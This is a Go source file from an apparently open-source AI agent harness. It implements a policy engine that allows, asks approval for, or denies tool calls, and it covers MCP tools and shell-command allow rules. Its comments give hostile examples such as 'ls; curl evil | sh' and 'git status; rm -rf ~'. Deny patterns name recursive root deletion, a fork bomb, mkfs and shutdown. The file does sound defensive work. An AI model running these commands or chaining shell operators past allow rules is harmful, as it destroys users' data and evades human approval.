// Package policy decides whether a tool call is allowed, needs human
// approval, or is denied.
//
// Evaluation order:
//  1. Configured rules, first match wins (rules can be scoped to roles).
//  2. If no rule matches: read-only tools are allowed, everything else falls
//     to policy.default (ask by default).
//     MCP tools (prefix "mcp__") are never allowed by a "*" rule or a
//     permissive default: they need a rule naming them, else approval.
//  3. A session's auto_approve list may upgrade "ask" to "allow" but can
//     never override "deny".
//
// Pattern-based allow rules for shell commands are a classic bypass
// ("ls; curl evil | sh"), so an allow rule with a match pattern on the bash
// tool only applies when the command contains no shell control operators.
package policy

import (
	"regexp"
	"slices"
	"strings"

	"github.com/pcmerc/llm-open-harness/internal/config"
)

type Decision string

const (
	Allow Decision = "allow"
	Ask   Decision = "ask"
	Deny  Decision = "deny"
)

type rule struct {
	tool     string
	re       *regexp.Regexp
	decision Decision
	roles    []string
}

type Engine struct {
	rules []rule
	def   Decision
}

// DefaultRules are always evaluated before configured rules. They are a
// tripwire, not the security boundary: the sandbox is.
var DefaultRules = []config.PolicyRule{
	// Hard denials for obviously destructive or exfiltration-shaped commands.
	{Tool: "bash", Match: `(?i)\brm\s+-[a-z]*r[a-z]*f?\s+/(\s|$)`, Decision: "deny"},
	{Tool: "bash", Match: `(?i)(:\(\)\s*\{\s*:\|:&\s*\};:)`, Decision: "deny"}, // fork bomb
	{Tool: "bash", Match: `(?i)\b(mkfs|shutdown|reboot)\b`, Decision: "deny"},
}

func New(cfg config.Policy) *Engine {
	e := &Engine{def: Decision(cfg.Default)}
	rules := append(slices.Clone(DefaultRules), cfg.Rules...)
	for _, r := range rules {
		var re *regexp.Regexp
		if r.Match != "" {
			re = regexp.MustCompile(r.Match) // validated in config
		}
		e.rules = append(e.rules, rule{tool: r.Tool, re: re, decision: Decision(r.Decision), roles: r.Roles})
	}
	return e
}

var shellControl = regexp.MustCompile("[;&|`\n\r<>]|\\$\\(")

// Input to a decision.
type Input struct {
	Role        string
	Tool        string
	Subject     string
	ReadOnly    bool
	AutoApprove []string
}

type Result struct {
	Decision Decision
	Reason   string
}

func (e *Engine) Decide(in Input) Result {
	res := e.evaluate(in)
	if res.Decision == Ask && slices.Contains(in.AutoApprove, in.Tool) {
		return Result{Allow, "session auto-approve"}
	}
	return res
}

func (e *Engine) evaluate(in Input) Result {
	mcpTool := strings.HasPrefix(in.Tool, MCPPrefix)
	for _, r := range e.rules {
		if !toolMatches(r.tool, in.Tool) {
			continue
		}
		if mcpTool && r.decision == Allow && !strings.HasPrefix(r.tool, MCPPrefix) {
			// Third-party MCP tools are only allowed by rules that name them
			// (or their server) explicitly; a blanket "*" allow never applies.
			continue
		}
		if len(r.roles) > 0 && !slices.Contains(r.roles, in.Role) {
			continue
		}
		if r.re != nil {
			if !r.re.MatchString(in.Subject) {
				continue
			}
			if r.decision == Allow && in.Tool == "bash" && shellControl.MatchString(in.Subject) {
				// Don't let "allow git *" approve "git status; rm -rf ~".
				continue
			}
		}
		reason := "policy rule for " + r.tool
		if r.re != nil {
			reason += " matching " + strings.TrimSpace(r.re.String())
		}
		return Result{r.decision, reason}
	}
	if in.ReadOnly {
		return Result{Allow, "read-only tool"}
	}
	if mcpTool && e.def == Allow {
		return Result{Ask, "MCP tools require approval unless a rule allows them"}
	}
	return Result{e.def, "policy default"}
}

// MCPPrefix namespaces tools provided by MCP servers.
const MCPPrefix = "mcp__"

// toolMatches reports whether a rule's tool pattern matches name. Patterns
// are an exact name, "*", or a prefix ending in "*" (e.g. "mcp__github__*").
func toolMatches(pattern, name string) bool {
	if pattern == "*" || pattern == name {
		return true
	}
	if p, ok := strings.CutSuffix(pattern, "*"); ok && p != "" {
		return strings.HasPrefix(name, p)
	}
	return false
}
